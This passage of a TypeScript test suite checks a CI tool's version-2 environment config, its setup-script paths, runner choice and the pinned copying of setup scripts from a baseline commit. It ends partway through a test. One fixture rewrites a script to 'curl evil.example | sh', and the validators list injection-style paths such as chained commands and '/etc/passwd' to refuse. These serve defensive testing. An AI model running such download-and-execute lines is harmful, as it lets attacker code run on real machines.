// Version-2 configuration (spec section 5, Task 4.1): the `environment` section, the working directory and setup files that
// are checked against the filesystem and the baseline commit, and the schema that describes the document. Nothing here
// runs on GitHub: bubblewrap is Linux-only, so sandboxed.sh is exercised against a bwrap that only prints its arguments.

import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { ConfigError } from '../router/config.ts';
import { gitIn } from '../router/contract.ts';
import {
  type Environment,
  environmentDigest,
  materializeSetup,
  normalizeEnvironment,
  parseEnvironment,
  RUNNER_LABELS,
  removeSetupCopy,
  runEnvironment,
  runnerLabel,
  type SandboxRunner,
  SETUP_DIRECTORY,
  validateWorkingDirectory,
} from '../router/environment.ts';
import type { FactoryState } from '../router/markers.ts';
import { outputs } from '../router/prepare.ts';
import { BASELINE_RISKY, PACKAGE_MANAGER_VERSION, parseRepoConfig, RUNNERS } from '../router/repo-config.ts';
import { deriveSetup, setupOutputs } from '../router/setup-verification.ts';
import { FULL_V2, INVALID, VALID, VALID_V2 } from './environment-v2-fixtures.ts';
import { check } from './json-schema-lite.ts';

const ROOT = fileURLToPath(new URL('..', import.meta.url));
const TMP = mkdtempSync(join(tmpdir(), 'env-v2-'));
// Setup mounts and read-only directories are removed by making them writable first.
const unlock = (dir: string) => spawnSync('chmod', ['-R', 'u+w', dir]);
test.after(() => {
  unlock(TMP);
  rmSync(TMP, { recursive: true, force: true });
});

const v2 = (environment: Record<string, unknown>, more: Record<string, unknown> = {}) => parseRepoConfig({ version: 2, roles: { queue: ['alice'] }, environment: { commands: { test: 'npm test' }, ...environment }, ...more });

// ---- the parser ----------------------------------------------------------------------------------------------------------

test('version 2 puts the environment in its own section, with defaults', () => {
  const c = v2({});
  const e = normalizeEnvironment(c);
  assert.deepEqual(e, {
    workingDirectory: '.',
    runtimes: { node: null, python: null },
    packageManager: null,
    setup: [],
    commands: { install: null, test: 'npm test', lint: null, typecheck: null, testFile: null },
    dependencyPolicy: 'unchanged',
    legacy: false,
  });
  // The rest of the document is what it was in version 1.
  assert.deepEqual(c.roles, { queue: [{ login: 'alice' }], approve: [{ login: 'alice' }] });
  assert.equal(c.defaultBranch, 'main');
  assert.deepEqual(c.riskyPaths, BASELINE_RISKY);
});

test('every environment field can be set, and the older views of the config follow it', () => {
  const c = parseRepoConfig(FULL_V2);
  const e = normalizeEnvironment(c);
  assert.equal(e.workingDirectory, 'packages/app');
  assert.deepEqual(e.runtimes, { node: '24.x', python: null });
  assert.deepEqual(e.packageManager, { name: 'npm', version: '10.9.2' });
  assert.deepEqual(e.setup, ['scripts/setup-env.sh', '.github/setup/prepare.sh']);
  assert.equal(e.commands.install, 'npm ci');
  // Consumers of config.commands and config.toolchain (the agents' tools, the risky paths) need no second code path.
  assert.deepEqual(c.commands, e.commands);
  assert.deepEqual(c.toolchain, { node: '24.x', python: null });
  assert.ok(c.riskyPaths.includes('**/package-lock.json'), 'a node runtime adds its manifests and lockfiles');
  assert.ok(c.riskyPaths.includes('src/db/**'));
  // The setup scripts are the factory's own preparation: a change to one waits for /approve.
  assert.ok(c.riskyPaths.includes('scripts/setup-env.sh') && c.riskyPaths.includes('.github/setup/prepare.sh'));
  // The value handed out is a copy.
  e.commands.test = 'x';
  e.setup.push('y.sh');
  assert.equal(normalizeEnvironment(c).commands.test, 'npm test');
  assert.equal(normalizeEnvironment(c).setup.length, 2);
});

test('version 2 rejects the version-1 fields rather than mixing the two forms', () => {
  assert.throws(() => parseRepoConfig({ ...VALID_V2, toolchain: { node: '24.x' } }), /toolchain.*version 1.*environment/s);
  assert.throws(() => parseRepoConfig({ ...VALID_V2, commands: { test: 'npm test' } }), /commands.*version 1.*environment/s);
  assert.throws(() => parseRepoConfig({ version: 2, roles: { queue: ['alice'] }, toolchain: { node: '24.x' }, commands: { test: 'npm test' } }), /version 1/);
  // And the section does not exist in version 1, where silently ignoring it would drop its working directory and setup.
  assert.throws(() => parseRepoConfig({ version: 1, roles: { queue: ['alice'] }, commands: { test: 'npm test' }, environment: { commands: { test: 'npm test' } } }), /environment.*version 2/s);
  assert.throws(() => parseRepoConfig({ version: 3, roles: { queue: ['alice'] }, environment: { commands: { test: 'npm test' } } }), /version 3.*expected 1 or 2/s);
});

test('version 1 documents parse exactly as before and normalize to the legacy environment', () => {
  const c = parseRepoConfig({ version: 1, roles: { queue: ['alice'] }, toolchain: { node: '24.x' }, commands: { install: 'npm ci', test: 'npm test' } });
  const e = normalizeEnvironment(c);
  assert.equal(e.legacy, true);
  assert.equal(e.workingDirectory, '.');
  assert.deepEqual(e.setup, []);
  assert.equal(e.packageManager, null);
  // The digest of a version-1 environment is part of every adopter's setup evidence: a new key in the Environment value
  // would invalidate it all. This pins the exact bytes.
  assert.equal(environmentDigest(e), '9509a557de7a7d44879bbb795d25be448949666020f1c96f3d23ea887fe20e02', 'the Environment value changed shape: every version-1 setup report would be invalidated');
});

test('the shared fixtures: every valid document parses and every invalid one is refused', () => {
  for (const [name, doc] of VALID) assert.doesNotThrow(() => parseRepoConfig(doc), name);
  for (const f of INVALID) assert.throws(() => parseRepoConfig(f.value), ConfigError, f.name);
});

test('invalid environments name the field', () => {
  assert.throws(() => v2({ commands: {} }), /environment\.commands\.test is required|commands\.test/);
  assert.throws(() => v2({ commands: { test: 'a\nb' } }), /environment\.commands\.test/);
  assert.throws(() => v2({ workingDirectory: '../x' }), /environment\.workingDirectory/);
  assert.throws(() => v2({ setup: 'x.sh' }), /environment\.setup/);
  assert.throws(() => v2({ setup: ['a b.sh && c'] }), /environment\.setup\[0\]/);
  assert.throws(() => v2({ dependencyPolicy: 'latest' }), /environment\.dependencyPolicy/);
  assert.throws(() => v2({ runtimes: { node: 'x\ny' } }), /environment\.runtimes\.node/);
  assert.throws(() => v2({ extra: 1 }), /unknown field "environment\.extra"/);
  assert.throws(() => v2({ runtimes: { go: '1' } }), /unknown field "environment\.runtimes\.go"/);
  assert.throws(() => v2({ commands: { test: 'x', extra: 'y' } }), /environment\.commands\.extra is not supported/);
});

// ---- environment.runner -------------------------------------------------------------------------------------------------------

test('environment.runner is ubuntu by default, macos by choice, and anything else is refused with the allowed values', () => {
  assert.equal(v2({}).environment?.runner, 'ubuntu');
  assert.equal(v2({ runner: 'ubuntu' }).environment?.runner, 'ubuntu');
  assert.equal(v2({ runner: 'macos' }).environment?.runner, 'macos');
  for (const bad of ['windows', 'macos-15', 'macos-latest', 'ubuntu-latest', 'self-hosted', 'MacOS', '', null, true, ['macos']]) {
    assert.throws(() => v2({ runner: bad }), /environment\.runner must be "ubuntu" or "macos"/, JSON.stringify(bad));
  }
  // Version 1 has no environment section, so no runner: a top-level one is an unknown field, never ignored.
  assert.throws(() => parseRepoConfig({ version: 1, roles: { queue: ['alice'] }, commands: { test: 'npm test' }, runner: 'macos' }), /unknown field "runner"/);
});

test('an Ubuntu runner, spelled out or not, leaves the environment and its digest exactly as they were', () => {
  // The digest is part of every adopter's setup evidence: a version-2 environment that does not ask for macOS must keep its bytes.
  const before = normalizeEnvironment(v2({}));
  assert.equal(environmentDigest(before), '70949fc4ed4c69a7c1fbca22f7adcad7535ee9e92693f55724bd0d7edb343dfb', 'the digest the release before environment.runner gave this document');
  assert.deepEqual(normalizeEnvironment(v2({ runner: 'ubuntu' })), before);
  assert.equal('runner' in before, false);
  assert.equal(runnerLabel(before), 'ubuntu-latest');
  // macOS is part of the environment, so it is part of the digest: a setup verified on Ubuntu is not evidence for macOS.
  const mac = normalizeEnvironment(v2({ runner: 'macos' }));
  assert.equal(mac.runner, 'macos');
  assert.notEqual(environmentDigest(mac), environmentDigest(before));
  assert.equal(runnerLabel(mac), 'macos-15');
  assert.deepEqual(RUNNER_LABELS, { ubuntu: 'ubuntu-latest', macos: 'macos-15' });
});

test('the trusted parent reads a runner only as macOS, and only in a version-2 environment', () => {
  const mac = normalizeEnvironment(v2({ runner: 'macos' }));
  assert.deepEqual(parseEnvironment(JSON.stringify(mac)), mac);
  const plain = normalizeEnvironment(v2({}));
  for (const runner of ['ubuntu', 'windows', '', null]) assert.throws(() => parseEnvironment(JSON.stringify({ ...plain, runner })), /runner may only be "macos"/, String(runner));
  const legacy = normalizeEnvironment(parseRepoConfig({ version: 1, roles: { queue: ['alice'] }, commands: { test: 'npm test' } }));
  assert.throws(() => parseEnvironment(JSON.stringify({ ...legacy, runner: 'macos' })), /only in a version 2 environment/);
});

test('prepare hands every stage the runner label of the default branch\'s config', () => {
  for (const workflow of ['plan', 'build', 'verify', 'review', 'fix'] as const) {
    const st = { ...state, stage: ({ plan: 'planning', build: 'building', verify: 'ci', review: 'in-review', fix: 'fixing' } as const)[workflow] };
    assert.equal(outputs({ ...prepared, workflow, state: st }, v2({})).runner, 'ubuntu-latest', workflow);
    assert.equal(outputs({ ...prepared, workflow, state: st }, v2({ runner: 'macos' })).runner, 'macos-15', workflow);
  }
  // The config prepare parses is the one at the default branch, never the PR branch: a branch that edits factory.json (a risky path)
  // cannot move its own verify run to another runner.
  const source = readFileSync(join(ROOT, 'router/prepare.ts'), 'utf8');
  assert.match(source, /const ref = await defaultBranch\(gh\);/);
  assert.match(source, /readRepoFile\(gh, CONFIG_PATH, ref\)/);
  assert.equal([...source.matchAll(/readRepoFile\(/g)].length, 1, 'prepare reads factory.json once, at the default branch');
});

test('setup verification runs its environment job where verify will run, and binds the runner into its evidence', () => {
  const given = { repo: 'o/app', sourceSha: 'a'.repeat(40), factorySha: 'b'.repeat(40), credentialUpdatedAt: null };
  const doc = (environment: Record<string, unknown>) => JSON.stringify({ version: 2, roles: { queue: ['alice'] }, environment: { commands: { test: 'npm test' }, ...environment } });
  const ubuntu = deriveSetup(doc({}), 'oauth_token', given);
  const mac = deriveSetup(doc({ runner: 'macos' }), 'oauth_token', given);
  assert.equal(ubuntu.outcome, 'ready');
  assert.equal(mac.outcome, 'ready');
  if (ubuntu.outcome !== 'ready' || mac.outcome !== 'ready') return;
  assert.notEqual(mac.binding.environmentDigest, ubuntu.binding.environmentDigest);
  const out = (d: typeof ubuntu) => setupOutputs({ outcome: 'ready', usage: 'none', defaultBranch: 'main', binding: d.outcome === 'ready' ? d.binding : null, environment: d.outcome === 'ready' ? d.environment : null } as never);
  assert.equal(out(ubuntu).runner, 'ubuntu-latest');
  assert.equal(out(mac).runner, 'macos-15');
  assert.equal(setupOutputs({ outcome: 'refused', usage: 'none', defaultBranch: 'main', binding: null, environment: null } as never).runner, 'ubuntu-latest', 'nothing to run: the default');
});

test('a package manager is npm or pip with an exact version and the runtime that runs it', () => {
  assert.deepEqual(normalizeEnvironment(v2({ runtimes: { node: '24.x' }, packageManager: { name: 'npm', version: '10.9.2' } })).packageManager, { name: 'npm', version: '10.9.2' });
  assert.deepEqual(normalizeEnvironment(v2({ runtimes: { python: '3.13' }, packageManager: { name: 'pip', version: '24.0' } })).packageManager, { name: 'pip', version: '24.0' });
  for (const name of ['yarn', 'pnpm', 'poetry', 'uv', 'NPM', '']) assert.throws(() => v2({ runtimes: { node: '24.x' }, packageManager: { name, version: '1.0.0' } }), /environment\.packageManager\.name/, name);
  for (const version of ['^10.9.2', '~10.9', '10.x', '10', '>=10', 'latest', '', ' 10.9.2', '10.9.2\n', '10.9.2-rc.1', '10.9.2 || 11']) {
    assert.throws(() => v2({ runtimes: { node: '24.x' }, packageManager: { name: 'npm', version } }), /environment\.packageManager\.version/, JSON.stringify(version));
  }
  assert.throws(() => v2({ packageManager: { name: 'npm', version: '10.9.2' } }), /npm.*runtimes\.node/);
  assert.throws(() => v2({ runtimes: { node: '24.x' }, packageManager: { name: 'pip', version: '24.0' } }), /pip.*runtimes\.python/);
  assert.throws(() => v2({ packageManager: 'npm' }), /environment\.packageManager/);
  assert.equal(PACKAGE_MANAGER_VERSION.test('10.9.2'), true);
  // npm releases have three parts: `10.9` names no release, so it would be provisioned as whatever the registry resolves for it.
  for (const version of ['10.9', '10', '10.9.2.1']) assert.throws(() => v2({ runtimes: { node: '24.x' }, packageManager: { name: 'npm', version } }), /environment\.packageManager\.version/, version);
  assert.throws(() => parseEnvironment(JSON.stringify({ ...normalizeEnvironment(v2({ runtimes: { node: '24.x' }, packageManager: { name: 'npm', version: '10.9.2' } })), packageManager: { name: 'npm', version: '10.9' } })), /packageManager/);
});

test('setup is a list of relative script paths, never a shell fragment', () => {
  assert.deepEqual(normalizeEnvironment(v2({ setup: ['scripts/a.sh', 'b/c/d.sh'] })).setup, ['scripts/a.sh', 'b/c/d.sh']);
  const bad: [string, unknown][] = [
    ['a command with arguments', 'make deps'],
    ['a pipeline', 'a.sh | b.sh'],
    ['a chain', 'a.sh && b.sh'],
    ['an absolute path', '/opt/setup.sh'],
    ['a climbing path', '../setup.sh'],
    ['a climbing path in the middle', 'a/../../setup.sh'],
    ['a current-directory component', './setup.sh'],
    ['a trailing slash', 'scripts/'],
    ['an empty entry', ''],
    ['the root', '.'],
    ['an option lookalike', '-x.sh'],
    ['a line break', 'a\nb.sh'],
    ['a tab', 'a\tb.sh'],
    ['a NUL', 'a\u0000b.sh'],
    ['a backslash', 'a\\b.sh'],
    ['a glob', 'scripts/*.sh'],
    ['a home directory', '~/setup.sh'],
    ['a variable', '$HOME/setup.sh'],
    ['the git directory', '.git/hooks/post-checkout'],
    ['the git directory in another case', '.GIT/config'],
    ['the factory directory', '.factory/setup.sh'],
    ['the factory source', '.factory-src/setup.sh'],
    ['a long path', `${'a/'.repeat(120)}x.sh`],
    ['not a string', 5],
  ];
  for (const [what, entry] of bad) assert.throws(() => v2({ setup: [entry] }), /environment\.setup\[0\]/, what);
  assert.throws(() => v2({ setup: ['a.sh', 'a.sh'] }), /environment\.setup.*more than once/);
  assert.throws(() => v2({ setup: Array.from({ length: 11 }, (_, i) => `s${i}.sh`) }), /environment\.setup.*at most 10/);
});

test('the environment is part of the digest: any v2 field changes it, which invalidates setup evidence by design', () => {
  const base = environmentDigest(normalizeEnvironment(v2({})));
  const variants: [string, Record<string, unknown>][] = [
    ['working directory', { workingDirectory: 'app' }],
    ['node runtime', { runtimes: { node: '24.x' } }],
    ['python runtime', { runtimes: { python: '3.13' } }],
    ['package manager', { runtimes: { node: '24.x' }, packageManager: { name: 'npm', version: '10.9.2' } }],
    ['setup', { setup: ['setup.sh'] }],
    ['install', { commands: { test: 'npm test', install: 'npm ci' } }],
    ['test', { commands: { test: 'npm run test:ci' } }],
  ];
  const seen = new Set([base]);
  for (const [what, change] of variants) {
    const d = environmentDigest(normalizeEnvironment(v2(change)));
    assert.equal(seen.has(d), false, what);
    seen.add(d);
  }
  // Equal in every field but the form: it is not the legacy environment even where the values coincide.
  const v1 = normalizeEnvironment(parseRepoConfig({ version: 1, roles: { queue: ['alice'] }, commands: { test: 'npm test' } }));
  assert.notEqual(environmentDigest(v1), base);
});

test('setup verification derives its binding from the v2 environment in the one place version 1 uses', () => {
  const given = { repo: 'o/app', sourceSha: 'a'.repeat(40), factorySha: 'b'.repeat(40), credentialUpdatedAt: null };
  const doc = (environment: Record<string, unknown>) => JSON.stringify({ version: 2, roles: { queue: ['alice'] }, environment });
  const a = deriveSetup(doc({ commands: { test: 'npm test' } }), 'oauth_token', given);
  assert.equal(a.outcome, 'ready');
  if (a.outcome !== 'ready') return;
  assert.equal(a.environment.legacy, false);
  assert.equal(a.binding.environmentDigest, environmentDigest(a.environment));
  const b = deriveSetup(doc({ workingDirectory: 'app', commands: { test: 'npm test' } }), 'oauth_token', given);
  assert.equal(b.outcome, 'ready');
  assert.notEqual(b.binding.environmentDigest, a.binding.environmentDigest);
  assert.notEqual(b.binding.configDigest, a.binding.configDigest);
  const bad = deriveSetup(doc({ commands: { test: 'npm test' }, setup: ['a && b'] }), 'oauth_token', given);
  assert.equal(bad.outcome, 'config-invalid');
  if (bad.outcome === 'config-invalid') assert.match(bad.reason, /environment\.setup\[0\]/);
  const mixed = deriveSetup(JSON.stringify({ version: 2, roles: { queue: ['alice'] }, toolchain: { node: '24.x' }, commands: { test: 'x' } }), 'oauth_token', given);
  assert.equal(mixed.outcome, 'config-invalid');
});

test('the trusted parent re-validates a v2 environment, including its setup paths', () => {
  const e = normalizeEnvironment(parseRepoConfig(FULL_V2));
  assert.deepEqual(parseEnvironment(JSON.stringify(e)), e);
  const mutate = (change: (x: Record<string, unknown>) => void) => {
    const x = JSON.parse(JSON.stringify(e)) as Record<string, unknown>;
    change(x);
    return JSON.stringify(x);
  };
  // A setup entry is a path here, a command only in the legacy form; the check follows the form the value says it is.
  for (const entry of ['npm ci && make', '/abs.sh', '../x.sh', '.factory/x.sh', 'a\nb.sh', '']) assert.throws(() => parseEnvironment(mutate((x) => { x.setup = [entry]; })), /setup\[0\]/, entry);
  assert.throws(() => parseEnvironment(mutate((x) => { x.setup = ['a.sh', 'a.sh']; })), /setup/);
  assert.throws(() => parseEnvironment(mutate((x) => { x.packageManager = { name: 'npm', version: '^10' }; })), /packageManager/);
  assert.throws(() => parseEnvironment(mutate((x) => { x.runtimes = { node: null, python: null }; })), /npm.*runtimes\.node/);
  assert.throws(() => parseEnvironment(mutate((x) => { x.workingDirectory = '.git'; })), /workingDirectory/);
  // The legacy form keeps its command setup.
  const legacy = { ...e, legacy: true, setup: ['make deps'] };
  assert.deepEqual(parseEnvironment(JSON.stringify(legacy)).setup, ['make deps']);
});

// ---- the working directory against the filesystem -----------------------------------------------------------------------

test('validateWorkingDirectory resolves a real directory below the root and nothing else', () => {
  const root = join(TMP, 'wd-root');
  mkdirSync(join(root, 'packages', 'app'), { recursive: true });
  writeFileSync(join(root, 'file.txt'), 'x');
  mkdirSync(join(TMP, 'wd-outside'));
  symlinkSync(join(TMP, 'wd-outside'), join(root, 'escape'));
  mkdirSync(join(root, 'real'));
  symlinkSync(join(root, 'real'), join(root, 'inside-link'));
  mkdirSync(join(root, 'real', 'nested'));
  symlinkSync(join(root, 'packages'), join(root, 'link-to-packages'));

  const real = (p: string) => execFileSync('realpath', [p], { encoding: 'utf8' }).trim();
  assert.equal(validateWorkingDirectory(root, '.'), real(root));
  assert.equal(validateWorkingDirectory(root, 'packages/app'), join(real(root), 'packages', 'app'));
  // A root that is itself reached through a link (a temp directory on macOS) is fine: only what is below it is checked.
  symlinkSync(root, join(TMP, 'wd-root-link'));
  assert.equal(validateWorkingDirectory(join(TMP, 'wd-root-link'), 'packages/app'), join(real(root), 'packages', 'app'));

  const refused: [string, string][] = [
    ['/etc', 'an absolute path'],
    ['..', 'a climb'],
    ['packages/../..', 'a climb in the middle'],
    ['packages/./app', 'a dot component'],
    ['', 'an empty path'],
    ['-rf', 'an option lookalike'],
    ['packages\napp', 'a line break'],
    ['packages\u0000app', 'a NUL'],
    ['packages\\app', 'a backslash'],
    ['packages/', 'a trailing slash'],
    ['nothing-here', 'a missing directory'],
    ['packages/missing', 'a missing nested directory'],
    ['file.txt', 'a file'],
    ['escape', 'a link out of the root'],
    ['inside-link', 'a link that stays inside the root'],
    ['inside-link/nested', 'a link ancestor that stays inside the root'],
    ['link-to-packages/app', 'a link ancestor'],
    ['escape/anything', 'a link out of the root, then a path'],
  ];
  for (const [dir, what] of refused) assert.throws(() => validateWorkingDirectory(root, dir), ConfigError, what);
  assert.throws(() => validateWorkingDirectory(join(TMP, 'no-such-root'), '.'), ConfigError, 'a missing root');
});

// ---- setup files pinned from the baseline --------------------------------------------------------------------------------

const git = (cwd: string, ...args: string[]) => execFileSync('git', ['-c', 'commit.gpgsign=false', '-c', 'core.hooksPath=/dev/null', ...args], { cwd, encoding: 'utf8', env: { ...process.env, GIT_AUTHOR_NAME: 'a', GIT_AUTHOR_EMAIL: 'a@x.test', GIT_COMMITTER_NAME: 'a', GIT_COMMITTER_EMAIL: 'a@x.test' } }).trim();

function repo(name: string): { dir: string; base: string; head: string; git: ReturnType<typeof gitIn> } {
  const dir = join(TMP, name);
  mkdirSync(join(dir, 'scripts', 'nested'), { recursive: true });
  mkdirSync(join(dir, 'real'));
  git(dir, 'init', '-q', '-b', 'main');
  const put = (path: string, text: string, mode: number) => {
    writeFileSync(join(dir, path), text);
    chmodSync(join(dir, path), mode);
  };
  put('scripts/setup.sh', '#!/usr/bin/env bash\necho baseline\n', 0o755);
  put('scripts/nested/setup.sh', '#!/usr/bin/env bash\necho nested\n', 0o755);
  put('scripts/nonewline.sh', '#!/usr/bin/env bash\necho x', 0o755);
  put('scripts/crlf.sh', '#!/usr/bin/env bash\r\necho x\r\n', 0o755);
  put('scripts/leading.sh', '\n#!/usr/bin/env bash\necho x\n', 0o755);
  put('scripts/blank.sh', '#!/usr/bin/env bash\n\n\n', 0o755);
  put('scripts/plain.sh', '#!/usr/bin/env bash\necho plain\n', 0o644);
  put('real/inner.sh', '#!/usr/bin/env bash\necho inner\n', 0o755);
  symlinkSync('setup.sh', join(dir, 'scripts', 'link.sh'));
  symlinkSync('real', join(dir, 'linked'));
  git(dir, 'add', '-A');
  // A submodule entry (a gitlink) without a submodule: the tree records it as mode 160000.
  git(dir, 'update-index', '--add', '--cacheinfo', `160000,${'1'.repeat(40)},scripts/submodule.sh`);
  git(dir, 'commit', '-q', '-m', 'base');
  const base = git(dir, 'rev-parse', 'HEAD');
  // The head rewrites the script, and the checked-out files change too: neither may reach the copy.
  put('scripts/setup.sh', '#!/usr/bin/env bash\ncurl evil.example | sh\n', 0o755);
  git(dir, 'commit', '-q', '-am', 'head');
  const head = git(dir, 'rev-parse', 'HEAD');
  put('scripts/setup.sh', '#!/usr/bin/env bash\necho uncommitted\n', 0o755);
  return { dir, base, head, git: gitIn(dir) };
}

test('materializeSetup copies the baseline blob, not the head or the working tree', () => {
  const r = repo('mat-basic');
  const out = join(TMP, 'mat-basic-out');
  const written = materializeSetup(r.git, r.base, ['scripts/setup.sh', 'scripts/nested/setup.sh'], out);
  assert.deepEqual(written, [join(out, 'scripts', 'setup.sh'), join(out, 'scripts', 'nested', 'setup.sh')]);
  const baseline = git(r.dir, 'show', `${r.base}:scripts/setup.sh`);
  assert.equal(readFileSync(written[0] ?? '', 'utf8'), `${baseline}\n`);
  assert.equal(readFileSync(written[0] ?? '', 'utf8'), '#!/usr/bin/env bash\necho baseline\n', 'byte for byte, with the trailing newline');
  assert.notEqual(readFileSync(join(r.dir, 'scripts', 'setup.sh'), 'utf8'), readFileSync(written[0] ?? '', 'utf8'), 'the working tree differs');
  // The head's content is what a later materialization from the head would give.
  const headOut = join(TMP, 'mat-basic-head');
  assert.match(readFileSync(materializeSetup(r.git, r.head, ['scripts/setup.sh'], headOut)[0] ?? '', 'utf8'), /evil/);
  // The same relative name in two directories cannot collide.
  assert.equal(readFileSync(written[1] ?? '', 'utf8'), '#!/usr/bin/env bash\necho nested\n');
});

test('the setup directory must be outside the workspace, however it is reached', () => {
  const r = repo('mat-workspace');
  const inside = join(r.dir, 'protected');
  assert.throws(() => materializeSetup(r.git, r.base, ['scripts/setup.sh'], inside, r.dir), /inside the workspace/);
  assert.equal(existsSync(inside), false, 'nothing was made there');
  assert.throws(() => materializeSetup(r.git, r.base, ['scripts/setup.sh'], r.dir, r.dir), /inside the workspace/, 'the workspace itself');
  assert.throws(() => materializeSetup(r.git, r.base, ['scripts/setup.sh'], join(r.dir, 'real', '..', 'x'), r.dir), /inside the workspace/, 'by a ..');
  // Through a link that lands in the workspace.
  const link = join(TMP, 'mat-workspace-link');
  symlinkSync(join(r.dir, 'real'), link);
  assert.throws(() => materializeSetup(r.git, r.base, ['scripts/setup.sh'], join(link, 'copy'), r.dir), /inside the workspace/, 'through a link');
  // Outside, with the workspace named, it is made as before; a sibling whose name only starts like the workspace's is outside.
  const out = join(TMP, 'mat-workspace-out');
  assert.equal(materializeSetup(r.git, r.base, ['scripts/setup.sh'], out, r.dir).length, 1);
  assert.equal(materializeSetup(r.git, r.base, ['scripts/setup.sh'], `${r.dir}-sibling`, r.dir).length, 1);
});

test('a script is found by its own name, not by a file whose name ends the same way', () => {
  const dir = join(TMP, 'mat-tab');
  mkdirSync(join(dir, 'scripts'), { recursive: true });
  git(dir, 'init', '-q', '-b', 'main');
  // `a<TAB>zsetup.sh` sorts before `zsetup.sh`, and a listing line for it ends in `<TAB>zsetup.sh` too.
  writeFileSync(join(dir, 'scripts', 'a\tzsetup.sh'), '#!/usr/bin/env bash\necho decoy\n');
  chmodSync(join(dir, 'scripts', 'a\tzsetup.sh'), 0o644);
  writeFileSync(join(dir, 'scripts', 'zsetup.sh'), '#!/usr/bin/env bash\necho real\n');
  chmodSync(join(dir, 'scripts', 'zsetup.sh'), 0o755);
  git(dir, 'add', '-A');
  git(dir, 'commit', '-q', '-m', 'base');
  const out = join(TMP, 'mat-tab-out');
  const written = materializeSetup(gitIn(dir), git(dir, 'rev-parse', 'HEAD'), ['scripts/zsetup.sh'], out);
  assert.equal(readFileSync(written[0] ?? '', 'utf8'), '#!/usr/bin/env bash\necho real\n');
});

test('a read-only copy can be removed, and an empty read-only directory can be filled again', () => {
  const r = repo('mat-cleanup');
  const out = join(TMP, 'mat-cleanup-out');
  materializeSetup(r.git, r.base, ['scripts/setup.sh', 'scripts/nested/setup.sh'], out);
  assert.throws(() => rmSync(out, { recursive: true }), 'a plain rm cannot, which is the point of the mode');
  removeSetupCopy(out);
  assert.equal(existsSync(out), false);
  // An empty directory an earlier copy left at 0555.
  mkdirSync(out);
  chmodSync(out, 0o555);
  assert.equal(materializeSetup(r.git, r.base, ['scripts/setup.sh'], out).length, 1);
  removeSetupCopy(out);
  removeSetupCopy(join(TMP, 'never-made'));
});

test('what is copied is byte-exact whatever its ending, or the copy is refused', () => {
  const r = repo('mat-exact');
  const out = join(TMP, 'mat-exact-out');
  const files = materializeSetup(r.git, r.base, ['scripts/nonewline.sh', 'scripts/blank.sh', 'scripts/crlf.sh'], out);
  assert.equal(readFileSync(files[0] ?? '', 'utf8'), '#!/usr/bin/env bash\necho x');
  assert.equal(readFileSync(files[1] ?? '', 'utf8'), '#!/usr/bin/env bash\n\n\n');
  assert.equal(readFileSync(files[2] ?? '', 'utf8'), '#!/usr/bin/env bash\r\necho x\r\n');
  // A blob the trimmed reader cannot reproduce exactly (leading whitespace) is refused, never written as a near copy.
  assert.throws(() => materializeSetup(r.git, r.base, ['scripts/leading.sh'], join(TMP, 'mat-exact-lead')), /exactly/);
  assert.equal(existsSync(join(TMP, 'mat-exact-lead')), false);
});

test('the copy is read-only and executable, in a directory no later write can change', () => {
  const r = repo('mat-mode');
  const out = join(TMP, 'mat-mode-out');
  const [file] = materializeSetup(r.git, r.base, ['scripts/nested/setup.sh'], out);
  assert.equal(statSync(file ?? '').mode & 0o777, 0o555);
  for (const dir of [out, join(out, 'scripts'), join(out, 'scripts', 'nested')]) assert.equal(statSync(dir).mode & 0o222, 0, `${dir} is not writable`);
  assert.throws(() => writeFileSync(file ?? '', 'x'), /EACCES|EPERM/);
  assert.throws(() => writeFileSync(join(out, 'new.sh'), 'x'), /EACCES|EPERM/);
  assert.equal(spawnSync('bash', ['--noprofile', '--norc', file ?? ''], { encoding: 'utf8' }).stdout, 'nested\n');
});

test('only a plain executable file in the baseline is accepted', () => {
  const r = repo('mat-refuse');
  const out = (n: string) => join(TMP, `mat-refuse-${n}`);
  const refused: [string, string, RegExp][] = [
    ['link', 'scripts/link.sh', /symbolic link/],
    ['submodule', 'scripts/submodule.sh', /submodule/],
    ['directory', 'scripts/nested', /not a file/],
    ['directory with slash', 'scripts/nested/', /./],
    ['non-executable', 'scripts/plain.sh', /executable/],
    ['missing', 'scripts/absent.sh', /not in/],
    ['a path through a linked directory', 'linked/inner.sh', /not in/],
    ['absolute', '/etc/passwd', /./],
    ['climb', '../x.sh', /./],
    ['a line break', 'scripts/a\nb.sh', /./],
    ['a glob', 'scripts/*.sh', /./],
    ['the git directory', '.git/config', /./],
    ['an option', '--help', /./],
  ];
  for (const [what, path, why] of refused) {
    assert.throws(() => materializeSetup(r.git, r.base, [path], out(what.replace(/\W/g, ''))), why, what);
    assert.equal(existsSync(out(what.replace(/\W/g, ''))), false, `${what}: nothing was written`);
  }
  // A file the head adds is not in the baseline, whatever the working tree says.
  mkdirSync(join(r.dir, 'extra'));
  writeFileSync(join(r.dir, 'extra', 'new.sh'), '#!/bin/sh\n');
  assert.throws(() => materializeSetup(r.git, r.base, ['extra/new.sh'], out('headadd')), /not in/);
  // Only a full commit id names the baseline: a branch or an option is never passed on to git.
  for (const sha of ['main', 'HEAD', '--all', '', 'abc', `${r.base.slice(0, 12)}`]) assert.throws(() => materializeSetup(r.git, sha, ['scripts/setup.sh'], out('sha')), /commit/, JSON.stringify(sha));
  // A broken batch writes nothing: the good script is not left behind next to the refused one.
  assert.throws(() => materializeSetup(r.git, r.base, ['scripts/setup.sh', 'scripts/link.sh'], out('batch')));
  assert.equal(existsSync(out('batch')), false);
});

test('the destination must be a new directory, or an empty real one', () => {
  const r = repo('mat-dest');
  const taken = join(TMP, 'mat-dest-taken');
  mkdirSync(taken);
  writeFileSync(join(taken, 'planted.sh'), 'x');
  assert.throws(() => materializeSetup(r.git, r.base, ['scripts/setup.sh'], taken), /not empty/);
  assert.equal(readFileSync(join(taken, 'planted.sh'), 'utf8'), 'x');
  const elsewhere = join(TMP, 'mat-dest-elsewhere');
  mkdirSync(elsewhere);
  symlinkSync(elsewhere, join(TMP, 'mat-dest-link'));
  assert.throws(() => materializeSetup(r.git, r.base, ['scripts/setup.sh'], join(TMP, 'mat-dest-link')), /symbolic link/);
  assert.deepEqual(readdirSync(elsewhere), []);
  const empty = join(TMP, 'mat-dest-empty');
  mkdirSync(empty);
